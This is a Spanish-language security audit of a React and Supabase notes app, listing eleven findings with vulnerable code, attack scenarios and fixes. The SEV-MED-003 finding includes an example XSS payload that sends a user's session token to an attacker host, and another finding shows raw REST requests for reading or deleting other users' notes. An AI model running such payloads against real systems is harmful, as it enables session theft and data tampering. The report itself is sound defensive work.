# Security Audit Report — 2026-04-27

## Resumen ejecutivo

- **Total de hallazgos: 11** (Critical: 0, High: 0, Medium: 3, Low: 5, Info: 3)
- **Top 3 riesgos:**
  1. Ausencia total de security headers (CSP, HSTS, X-Frame-Options) en el deploy de Vercel, dejando la app sin defensa contra XSS, clickjacking e inyeccion de recursos.
  2. Queries de lectura, update y delete de notas no filtran por `user_id` a nivel aplicacion — dependen exclusivamente de RLS de Supabase. Si RLS se desactiva accidentalmente, es IDOR directo sobre todas las notas de todos los usuarios.
  3. JWT de sesion almacenado en `localStorage` por defecto de Supabase. Combinado con la ausencia de CSP, cualquier XSS futuro roba la sesion completa.
- **Veredicto general:** La aplicacion tiene una postura de seguridad razonable para un MVP: usa TypeScript strict, RLS bien configurado en Supabase, no tiene XSS sinks (`dangerouslySetInnerHTML`, `innerHTML`, `eval`), y el editor Tiptap renderiza contenido de forma segura a traves de ProseMirror. No se encontraron vulnerabilidades Critical ni High explotables ahora mismo. Los hallazgos Medium son gaps de defense-in-depth que se vuelven criticos si cambia alguna condicion (se agrega una extension de Tiptap insegura, se desactiva RLS por error, etc.). Se recomienda cerrar los Medium antes de exponer la app a usuarios reales.

## Threat model

### Arquitectura observada

SPA pura (React 19 + Vite) desplegada en Vercel. No existe server-side propio: el frontend habla directamente con Supabase (Auth + PostgreSQL). La autenticacion usa email/password via Supabase Auth. Las notas se almacenan como JSONB editado con Tiptap (StarterKit). El drag & drop usa @dnd-kit para reordenar notas, persistiendo posiciones via updates individuales.

### Stack y frameworks

- React 19.2.5, Vite 6.4.2, TypeScript 6.0.3
- @supabase/supabase-js 2.105.0
- @tiptap/react 3.22.4 + StarterKit
- @dnd-kit/core 6.3.1 + @dnd-kit/sortable 10.0.0
- react-router-dom 7.14.2
- Deploy: Vercel (SPA rewrite)

### Assets criticos identificados

1. **Credenciales de usuario** — email/password manejados por Supabase Auth
2. **Sesion JWT** — almacenada en `localStorage` por el SDK de Supabase
3. **Contenido de notas** — datos personales del usuario (JSONB en PostgreSQL)
4. **Supabase anon key** — clave publica expuesta en el bundle del cliente (by design)

### Superficies de ataque principales

1. **Formularios de auth** (Login, Register) — entrada de email/password
2. **Editor Tiptap** — entrada de contenido rich text almacenado como JSON
3. **API de Supabase (REST)** — accesible con la anon key publica; toda la authz depende de RLS
4. **Vercel hosting** — configuracion de headers, rewrites, CORS
5. **Dependencias npm** — supply chain via pnpm

---

## Hallazgos detallados

### [SEV-MED-001] Ausencia de Security Headers en Deploy de Vercel

- **Severidad**: Medium
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Confianza**: Confirmado
- **Ubicacion**: `vercel.json:1-3`
- **Categoria**: Configuration / Headers

**Descripcion**
El archivo `vercel.json` solo configura un rewrite para SPA routing. No define ningun security header. Esto significa que la app se sirve sin:

- `Content-Security-Policy` — sin restriccion de origenes para scripts, styles, fetch
- `Strict-Transport-Security` — sin forzar HTTPS
- `X-Frame-Options` / `Content-Security-Policy: frame-ancestors` — vulnerable a clickjacking
- `X-Content-Type-Options` — sin prevencion de MIME sniffing
- `Referrer-Policy` — referrer completo se envia a terceros
- `Permissions-Policy` — sin restriccion de APIs del navegador

**Codigo vulnerable**

```json
{
  "rewrites": [{ "source": "/(.*)", "destination": "/index.html" }]
}
```

**Escenario de explotacion**

1. Un atacante embebe la app en un `<iframe>` en un sitio malicioso.
2. Superpone elementos invisibles sobre los botones de la app (clickjacking).
3. El usuario, creyendo interactuar con el sitio malicioso, ejecuta acciones en la app (eliminar notas, cambiar datos).
4. Sin CSP, si en el futuro se introduce un vector XSS (extension de Tiptap, CDN comprometido, dependencia con XSS), no hay barrera que impida la ejecucion de scripts arbitrarios.

**Impacto**
Clickjacking sobre acciones del usuario autenticado. Si combinado con XSS futuro: robo de sesion, exfiltracion de notas, account takeover completo.

**Solucion propuesta**

```diff
 {
+  "headers": [
+    {
+      "source": "/(.*)",
+      "headers": [
+        {
+          "key": "Content-Security-Policy",
+          "value": "default-src 'self'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self' https://*.supabase.co; img-src 'self' data:; font-src 'self'; frame-ancestors 'none'; base-uri 'self'; form-action 'self'"
+        },
+        { "key": "Strict-Transport-Security", "value": "max-age=63072000; includeSubDomains; preload" },
+        { "key": "X-Content-Type-Options", "value": "nosniff" },
+        { "key": "X-Frame-Options", "value": "DENY" },
+        { "key": "Referrer-Policy", "value": "strict-origin-when-cross-origin" },
+        { "key": "Permissions-Policy", "value": "camera=(), microphone=(), geolocation=()" }
+      ]
+    }
+  ],
   "rewrites": [{ "source": "/(.*)", "destination": "/index.html" }]
 }
```

**Notas adicionales**
El valor de `style-src 'unsafe-inline'` es necesario porque Tiptap/ProseMirror inyecta estilos inline para el editor. Si se migra a clases CSS puras, se puede eliminar `'unsafe-inline'`. Referencia: [OWASP Secure Headers](https://owasp.org/www-project-secure-headers/).

---

### [SEV-MED-002] Queries sin Filtro de user_id — Autorizacion Delegada 100% a RLS

- **Severidad**: Medium
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Confianza**: Confirmado
- **Ubicacion**: `src/lib/supabase/notes.ts:5-10, 32-40, 42-51, 53-58`
- **Categoria**: Authorization / IDOR (latente)

**Descripcion**
Las funciones `fetchNotes()`, `updateNote()`, `deleteNote()` y `updateNotePositions()` no incluyen `.eq('user_id', userId)` en sus queries. Toda la autorizacion depende exclusivamente de las RLS policies de Supabase.

Si RLS se desactiva accidentalmente (un `ALTER TABLE notes DISABLE ROW LEVEL SECURITY` en una migracion, un cambio de configuracion, o uso del service_role key desde otro servicio), estas funciones operarian sobre notas de TODOS los usuarios sin restriccion.

**Codigo vulnerable**

```typescript
// fetchNotes — sin filtro de user_id
export async function fetchNotes(): Promise<Note[]> {
  const { data, error } = await supabase
    .from('notes')
    .select('*')
    .order('position', { ascending: true })
  // ...
}

// updateNote — solo filtra por id, no por user_id
export async function updateNote(id: string, updates: NoteUpdate): Promise<Note> {
  // ...
  const { data, error } = await supabase
    .from('notes')
    .update(payload)
    .eq('id', id)
    .select()
    .single()
  // ...
}

// deleteNote — solo filtra por id
export async function deleteNote(id: string): Promise<void> {
  const { error } = await supabase.from('notes').delete().eq('id', id)
  // ...
}

// updateNotePositions — solo filtra por id
const promises = updates.map(({ id, position }) =>
  supabase.from('notes').update({ position }).eq('id', id)
)
```

**Escenario de explotacion**

1. Un desarrollador agrega una migracion que accidentalmente desactiva RLS en `notes`.
2. Un usuario autenticado (o un atacante con un JWT valido) llama directamente al API REST de Supabase.
3. `GET /rest/v1/notes?select=*` devuelve TODAS las notas de TODOS los usuarios.
4. `PATCH /rest/v1/notes?id=eq.<uuid-de-otro-usuario>` modifica notas ajenas.
5. `DELETE /rest/v1/notes?id=eq.<uuid-de-otro-usuario>` elimina notas ajenas.

**Impacto**
Lectura, modificacion y eliminacion de todas las notas de todos los usuarios (IDOR completo). Condicional a que RLS se desactive.

**Solucion propuesta**

```diff
-export async function fetchNotes(): Promise<Note[]> {
+export async function fetchNotes(userId: string): Promise<Note[]> {
   const { data, error } = await supabase
     .from('notes')
     .select('*')
+    .eq('user_id', userId)
     .order('position', { ascending: true })
```

```diff
 export async function updateNote(id: string, updates: NoteUpdate): Promise<Note> {
+  const { data: { user } } = await supabase.auth.getUser()
+  if (!user) throw new Error('Not authenticated')
   // ...
   const { data, error } = await supabase
     .from('notes')
     .update(payload)
     .eq('id', id)
+    .eq('user_id', user.id)
     .select()
     .single()
```

```diff
-export async function deleteNote(id: string): Promise<void> {
-  const { error } = await supabase.from('notes').delete().eq('id', id)
+export async function deleteNote(id: string, userId: string): Promise<void> {
+  const { error } = await supabase.from('notes').delete().eq('id', id).eq('user_id', userId)
```

```diff
-export async function updateNotePositions(
+export async function updateNotePositions(
+  userId: string,
   updates: Array<{ id: string; position: number }>
 ): Promise<void> {
   const promises = updates.map(({ id, position }) =>
-    supabase.from('notes').update({ position }).eq('id', id)
+    supabase.from('notes').update({ position }).eq('id', id).eq('user_id', userId)
   )
```

Actualizar los callers en `useNotes.ts` y `useDashboard.ts` para pasar `user.id`.

**Notas adicionales**
Esto no reemplaza RLS — es defense-in-depth. Ambas capas deben existir. Referencia: [OWASP IDOR Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Insecure_Direct_Object_Reference_Prevention_Cheat_Sheet.html).

---

### [SEV-MED-003] JWT de Sesion Almacenado en localStorage

- **Severidad**: Medium
- **CWE**: CWE-922 (Insecure Storage of Sensitive Information)
- **Confianza**: Confirmado
- **Ubicacion**: `src/lib/supabase/client.ts:5-6` (configuracion por defecto del SDK)
- **Categoria**: Auth / Session Management

**Descripcion**
El SDK de Supabase almacena el JWT de sesion en `localStorage` por defecto. `localStorage` es accesible desde cualquier JavaScript ejecutandose en el mismo origen. Si un atacante logra ejecutar JS en el contexto de la app (XSS), puede leer `localStorage`, extraer el JWT y usarlo para autenticarse como la victima desde cualquier dispositivo.

A diferencia de cookies `HttpOnly` (que el JS no puede leer), `localStorage` no tiene proteccion contra lectura desde scripts.

**Codigo vulnerable**

```typescript
// El SDK usa localStorage por defecto para persistir la sesion
export const supabase = createClient<Database>(supabaseUrl, supabaseKey)
```

**Escenario de explotacion**

1. Se descubre un XSS en la app (por ejemplo, via una extension de Tiptap futura o un CDN comprometido).
2. El payload XSS ejecuta: `fetch('https://attacker.com/steal?token=' + localStorage.getItem('sb-<project-ref>-auth-token'))`.
3. El atacante obtiene el JWT completo (access_token + refresh_token).
4. Usa el JWT para autenticarse como la victima y acceder a todas sus notas.

**Impacto**
Account takeover completo si se combina con cualquier vector XSS. El atacante obtiene acceso a todas las notas y puede modificar/eliminar datos.

**Solucion propuesta**

Opcion A — Mover a cookies HttpOnly (requiere edge function o proxy):
No aplicable directamente con el modelo SPA-a-Supabase. Requiere un backend intermediario.

Opcion B — Mitigacion practica (implementar CSP estricta):
Cerrar SEV-MED-001 elimina el vector principal de XSS. Combinado con la ausencia actual de XSS sinks en el codigo, el riesgo se reduce significativamente.

Opcion C — Configurar almacenamiento custom en Supabase SDK:

```diff
-export const supabase = createClient<Database>(supabaseUrl, supabaseKey)
+export const supabase = createClient<Database>(supabaseUrl, supabaseKey, {
+  auth: {
+    flowType: 'pkce',
+    storage: {
+      getItem: (key) => {
+        try { return sessionStorage.getItem(key) } catch { return null }
+      },
+      setItem: (key, value) => {
+        try { sessionStorage.setItem(key, value) } catch {}
+      },
+      removeItem: (key) => {
+        try { sessionStorage.removeItem(key) } catch {}
+      },
+    },
+  },
+})
```

Esto mueve la sesion a `sessionStorage` (se pierde al cerrar la pestania, pero resiste mas que localStorage frente a ataques persistentes tipo XSS worm). No es una solucion completa pero reduce la ventana de ataque.

**Notas adicionales**
La mitigacion real es no tener XSS. La CSP de SEV-MED-001 es la defensa mas efectiva aqui. Referencia: [OWASP Session Management Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html).

---

### [SEV-LOW-001] Enumeracion de Usuarios via Mensajes de Error de Auth

- **Severidad**: Low
- **CWE**: CWE-204 (Observable Response Discrepancy)
- **Confianza**: Probable
- **Ubicacion**: `src/pages/Login.tsx:31`, `src/pages/Register.tsx:29`, `src/contexts/AuthContext.tsx:44,52`
- **Categoria**: Auth

**Descripcion**
Los mensajes de error de Supabase Auth se muestran directamente al usuario sin normalizar. Supabase retorna mensajes distintos para "usuario no existe" vs "password incorrecta" vs "usuario ya registrado", permitiendo a un atacante determinar que emails estan registrados.

**Codigo vulnerable**

```typescript
// AuthContext.tsx — el error.message de Supabase se propaga sin modificar
const signIn = useCallback(async (email: string, password: string) => {
  const { error } = await supabaseSignIn(email, password)
  return { error: error ? new Error(error.message) : null }
}, [])

// Login.tsx — el mensaje se muestra directamente
if (signInError) {
  setError(signInError.message)
}
```

**Escenario de explotacion**

1. El atacante intenta login con `victima@ejemplo.com` + password random.
2. Supabase retorna "Invalid login credentials" (existe pero password mal) o un mensaje distinto si no existe.
3. Repite con distintos emails para construir una lista de usuarios registrados.

**Impacto**
Enumeracion de cuentas. Util como paso previo para phishing, credential stuffing o ataques dirigidos.

**Solucion propuesta**

```diff
 const signIn = useCallback(async (email: string, password: string) => {
   const { error } = await supabaseSignIn(email, password)
-  return { error: error ? new Error(error.message) : null }
+  return { error: error ? new Error('Email o contrasena incorrectos') : null }
 }, [])
```

```diff
 const signUp = useCallback(async (email: string, password: string) => {
   const { data, error } = await supabaseSignUp(email, password)
   if (error) {
-    return { error: new Error(error.message), needsConfirmation: false }
+    return { error: new Error('No se pudo crear la cuenta. Verifica los datos e intenta de nuevo.'), needsConfirmation: false }
   }
```

---

### [SEV-LOW-002] Politica de Password Debil

- **Severidad**: Low
- **CWE**: CWE-521 (Weak Password Requirements)
- **Confianza**: Confirmado
- **Ubicacion**: `src/pages/Register.tsx:67` (HTML `minLength={6}`), `src/pages/Login.tsx:46` (HTML `minLength={6}`)
- **Categoria**: Auth

**Descripcion**
El unico requisito de password es un `minLength={6}` en el atributo HTML del input. No hay validacion de complejidad (mayusculas, numeros, simbolos). Supabase Auth por defecto solo requiere 6 caracteres.

**Codigo vulnerable**

```tsx
<input
  id="password"
  type="password"
  // ...
  minLength={6}
/>
```

**Escenario de explotacion**
Un usuario usa "123456" como password. Si la base de datos de Supabase se compromete (o si Supabase tiene un breach), passwords de 6 caracteres sin complejidad se crackean en segundos.

**Impacto**
Cuentas con passwords debiles son vulnerables a brute-force y credential stuffing.

**Solucion propuesta**

Validar complejidad en el cliente (Register.tsx) y confiar en que Supabase la refuerce server-side:

```diff
+function validatePassword(password: string): string | null {
+  if (password.length < 8) return 'La contrasena debe tener al menos 8 caracteres'
+  if (!/[A-Z]/.test(password)) return 'Debe incluir al menos una mayuscula'
+  if (!/[0-9]/.test(password)) return 'Debe incluir al menos un numero'
+  return null
+}

 async function handleSubmit(e: FormEvent) {
   e.preventDefault()
   setError(null)
+  const passwordError = validatePassword(password)
+  if (passwordError) {
+    setError(passwordError)
+    return
+  }
   setSubmitting(true)
```

---

### [SEV-LOW-003] Race Condition TOCTOU en Calculo de Posicion de Nota

- **Severidad**: Low
- **CWE**: CWE-367 (Time-of-Check Time-of-Use)
- **Confianza**: Confirmado
- **Ubicacion**: `src/lib/supabase/notes.ts:14-27`
- **Categoria**: Logic / Data Integrity

**Descripcion**
`createNote()` calcula la posicion de la nueva nota con una query separada (`SELECT max(position)`) y luego usa ese valor en el `INSERT`. Si dos notas se crean simultaneamente (dos pestanias, double-click rapido), ambas pueden obtener la misma posicion maxima y crear notas con posicion duplicada.

**Codigo vulnerable**

```typescript
export async function createNote(userId: string, input: NoteInsert): Promise<Note> {
  // Query 1: leer posicion maxima
  const { data: maxRow } = await supabase
    .from('notes')
    .select('position')
    .eq('user_id', userId)
    .order('position', { ascending: false })
    .limit(1)
    .single()

  const nextPosition = maxRow ? maxRow.position + 1 : 0

  // Query 2: insertar con la posicion calculada (puede estar stale)
  const { data, error } = await supabase
    .from('notes')
    .insert({ user_id: userId, /* ... */ position: nextPosition })
```

**Escenario de explotacion**

1. Usuario abre dos pestanias.
2. Hace click en "Nueva nota" en ambas casi simultaneamente.
3. Ambas leen `max(position) = 5`, ambas insertan con `position = 6`.
4. El orden visual se rompe.

**Impacto**
Inconsistencia en el orden de notas. No es un problema de seguridad per se, sino de integridad de datos.

**Solucion propuesta**
Usar una subquery atomica en el INSERT:

```diff
-  const { data: maxRow } = await supabase
-    .from('notes')
-    .select('position')
-    .eq('user_id', userId)
-    .order('position', { ascending: false })
-    .limit(1)
-    .single()
-
-  const nextPosition = maxRow ? maxRow.position + 1 : 0
-
-  const { data, error } = await supabase
-    .from('notes')
-    .insert({
-      user_id: userId,
-      title: input.title,
-      content: input.content as unknown as Json,
-      position: nextPosition,
-    })
-    .select()
-    .single()
+  const { data, error } = await supabase.rpc('create_note_with_position', {
+    p_user_id: userId,
+    p_title: input.title,
+    p_content: input.content,
+  })
```

Con una funcion SQL:

```sql
create or replace function create_note_with_position(
  p_user_id uuid, p_title text, p_content jsonb
) returns notes as $$
  insert into notes (user_id, title, content, position)
  values (
    p_user_id, p_title, p_content,
    coalesce((select max(position) + 1 from notes where user_id = p_user_id), 0)
  )
  returning *;
$$ language sql security invoker;
```

---

### [SEV-LOW-004] Updates de Posicion No Atomicos

- **Severidad**: Low
- **CWE**: CWE-362 (Race Condition)
- **Confianza**: Confirmado
- **Ubicacion**: `src/lib/supabase/notes.ts:42-51`
- **Categoria**: Logic / Data Integrity

**Descripcion**
`updateNotePositions()` envia un `UPDATE` individual por cada nota usando `Promise.all`. No hay transaccion: si alguno falla, los demas ya se ejecutaron, dejando posiciones inconsistentes.

**Codigo vulnerable**

```typescript
export async function updateNotePositions(
  updates: Array<{ id: string; position: number }>
): Promise<void> {
  const promises = updates.map(({ id, position }) =>
    supabase.from('notes').update({ position }).eq('id', id)
  )
  const results = await Promise.all(promises)
  const firstError = results.find((r) => r.error)
  if (firstError?.error) throw firstError.error
}
```

**Escenario de explotacion**

1. El usuario reordena notas (drag & drop).
2. La conexion se interrumpe a mitad de los updates.
3. Algunas notas tienen posicion nueva, otras la vieja.
4. Al recargar, el orden es impredecible.

**Impacto**
Inconsistencia en el orden de notas tras fallo parcial de red.

**Solucion propuesta**
Mover a una RPC con transaccion SQL:

```sql
create or replace function update_note_positions(
  p_updates jsonb
) returns void as $$
  update notes set
    position = (u->>'position')::int,
    updated_at = now()
  from jsonb_array_elements(p_updates) as u
  where notes.id = (u->>'id')::uuid
    and notes.user_id = auth.uid();
$$ language sql security invoker;
```

---

### [SEV-LOW-005] Confirmacion de Email Deshabilitada

- **Severidad**: Low
- **CWE**: CWE-287 (Improper Authentication)
- **Confianza**: Necesita verificacion
- **Ubicacion**: `supabase/config.toml:20`
- **Categoria**: Auth / Configuration

**Descripcion**
La configuracion local de Supabase tiene `enable_confirmations = false`. Esto permite que cualquier persona cree una cuenta con un email que no controla y empiece a usarla inmediatamente. Si la misma configuracion aplica en produccion (Supabase Cloud tiene su propia config), un atacante podria crear cuentas con emails de terceros.

**Codigo vulnerable**

```toml
[auth.email]
enable_signup = true
enable_confirmations = false
```

**Escenario de explotacion**

1. Atacante se registra con `victima@ejemplo.com`.
2. Obtiene una cuenta activa sin demostrar que controla ese email.
3. Si la app agrega features basadas en email (compartir notas, notificaciones), el atacante recibe acceso como si fuera la victima.

**Impacto**
Suplantacion de identidad. Impacto actual bajo (la app es personal), pero crece si se agregan features sociales.

**Solucion propuesta**

```diff
 [auth.email]
 enable_signup = true
-enable_confirmations = false
+enable_confirmations = true
```

Verificar la configuracion en Supabase Cloud (Dashboard > Authentication > Settings). El `config.toml` solo aplica al entorno local.

---

### [SEV-INFO-001] Funcion SECURITY DEFINER Almacena Metadata Sin Validar

- **Severidad**: Info
- **CWE**: CWE-79 (XSS — latente)
- **Confianza**: Necesita verificacion
- **Ubicacion**: `supabase/migrations/20260427190123_create_profiles.sql:13-17`
- **Categoria**: Database / XSS (futuro)

**Descripcion**
El trigger `handle_new_user()` es `SECURITY DEFINER` (ejecuta con privilegios del owner, no del caller) y almacena `raw_user_meta_data->>'full_name'` y `raw_user_meta_data->>'avatar_url'` directamente en la tabla `profiles` sin validacion. Actualmente, el signup no envia metadata (el formulario de Register solo pide email y password), y la app no renderiza datos de profiles. Pero si en el futuro se agrega un campo de nombre en el registro o se muestran perfiles, un atacante podria inyectar HTML/JS como `full_name`.

**Codigo relevante**

```sql
create or replace function public.handle_new_user()
returns trigger as $$ begin
  insert into public.profiles (id, full_name, avatar_url)
  values (new.id, new.raw_user_meta_data->>'full_name', new.raw_user_meta_data->>'avatar_url');
  return new;
end; $$ language plpgsql security definer;
```

**Solucion propuesta**
Agregar validacion basica en la funcion:

```sql
create or replace function public.handle_new_user()
returns trigger as $$ begin
  insert into public.profiles (id, full_name, avatar_url)
  values (
    new.id,
    left(new.raw_user_meta_data->>'full_name', 100),
    case
      when new.raw_user_meta_data->>'avatar_url' ~ '^https?://'
      then left(new.raw_user_meta_data->>'avatar_url', 500)
      else null
    end
  );
  return new;
end; $$ language plpgsql security definer;
```

---

### [SEV-INFO-002] Sin Rate Limiting Client-Side en Formularios de Auth

- **Severidad**: Info
- **CWE**: CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Confianza**: Confirmado
- **Ubicacion**: `src/pages/Login.tsx:22-33`, `src/pages/Register.tsx:26-38`
- **Categoria**: Auth

**Descripcion**
Los formularios de login y registro no implementan ninguna limitacion de intentos en el cliente. Un atacante puede enviar requests ilimitados al endpoint de Supabase Auth. La mitigacion depende del rate limiting server-side de Supabase (que existe: por defecto 30 requests/min por IP para auth).

**Solucion propuesta**
Deshabilitar el boton de submit por N segundos tras un error. Agregar un contador de intentos. Mostrar CAPTCHA despues de 5 intentos fallidos.

---

### [SEV-INFO-003] Anon Key de Supabase Publica en el Bundle del Cliente

- **Severidad**: Info
- **CWE**: N/A (by design)
- **Confianza**: Confirmado
- **Ubicacion**: `src/lib/supabase/client.ts:4`, `.env:2`
- **Categoria**: Configuration

**Descripcion**
La anon key de Supabase esta prefijada con `VITE_`, lo que la incluye en el bundle JavaScript publico. Esto es el comportamiento esperado: la anon key es publica por diseno en Supabase, y toda la seguridad depende de RLS. Documentamos esto para que el equipo entienda que la seguridad de datos NO depende de mantener esta clave secreta, sino de que las RLS policies esten correctas.

La clave real de peligro seria el `SUPABASE_SERVICE_ROLE_KEY` (presente en `.env.example` pero NO en `.env` y sin prefijo `VITE_`). Si alguien agrega el service role key con prefijo `VITE_`, se expone acceso sin RLS a toda la base de datos.

**Solucion propuesta**
Agregar un check en CI o un comentario en `.env.example`:

```diff
 # Supabase - usar valores locales de `supabase start` o los del proyecto en cloud
 VITE_SUPABASE_URL=http://localhost:54321
 VITE_SUPABASE_ANON_KEY=tu-anon-key-local
-SUPABASE_SERVICE_ROLE_KEY=tu-service-role-key-local
+# PELIGRO: NUNCA usar prefijo VITE_ para esta variable. Bypass total de RLS.
+# Solo usar en scripts server-side / edge functions.
+SUPABASE_SERVICE_ROLE_KEY=tu-service-role-key-local
```

---

## Recomendaciones transversales

1. **Implementar security headers en Vercel** (SEV-MED-001). Es el cambio de mayor impacto con menor esfuerzo. Un solo archivo cierra clickjacking, forza HTTPS, y prepara la defensa contra XSS.

2. **Agregar `user_id` filter en todas las queries** (SEV-MED-002). No eliminar RLS — es defense-in-depth. Ambas capas deben existir.

3. **Configurar CSP reporting**. Ademas de la CSP en modo enforce, agregar `report-uri` o `report-to` para detectar intentos de inyeccion en produccion.

4. **Habilitar confirmacion de email en produccion**. Verificar la config en Supabase Cloud Dashboard, no solo en `config.toml` local.

5. **Agregar dependency scanning automatico**. Configurar `pnpm audit` en un pre-push hook o en CI (cuando se agregue).

6. **Considerar agregar CI/CD con GitHub Actions**. El repo no tiene pipelines. Un workflow basico con `pnpm audit`, `pnpm typecheck`, y `pnpm test:run` detectaria regresiones de seguridad.

7. **Monitorear el uso de SECURITY DEFINER**. Cada funcion con este atributo es un vector potencial de escalacion de privilegios. Documentar por que es necesario y auditar periodicamente.

## Apendice: areas revisadas sin hallazgos

- **XSS sinks**: No se encontro uso de `dangerouslySetInnerHTML`, `innerHTML`, `document.write`, `eval`, `Function()`, template literals en sinks DOM, ni `href` dinamicos con esquemas `javascript:`. El editor Tiptap renderiza contenido via ProseMirror (DOM seguro), no via innerHTML.
- **SQL injection**: Todas las queries usan el SDK de Supabase con metodos encadenados (`.eq()`, `.insert()`, etc.) que parametrizan automaticamente. No hay concatenacion de strings en queries.
- **Open redirect**: Todas las navegaciones usan `<Navigate to="..." replace />` con rutas hardcodeadas. No hay parametros de URL usados para redireccion.
- **Prototype pollution**: No se encontro uso de `Object.assign` con input de usuario, ni `lodash.merge`, ni deep-merge de objetos no confiables.
- **Command injection / SSRF**: No hay codigo server-side. No hay `fetch`/`axios` con URLs derivadas de input de usuario (solo hacia Supabase con URL hardcodeada en env).
- **RLS policies**: Las 4 policies de `notes` y las 2 de `profiles` estan correctamente scoped a `auth.uid()`.
- **Dependencias**: No se detectaron paquetes con CVEs conocidos criticos en las versiones actuales. No hay typosquatting evidente. `pnpm.onlyBuiltDependencies` restringe scripts de build a `esbuild`.
- **Archivos publicos**: Solo `vite.svg` en `public/`. Sin leaks de datos, source maps, ni archivos de config expuestos.
- **Secretos en git**: `.env` esta en `.gitignore` y no esta trackeada. No hay secretos hardcodeados en el codigo fuente ni en comentarios.
- **CSRF**: No aplica. La app usa JWTs via Supabase SDK (no cookies de sesion), por lo que CSRF no es un vector.
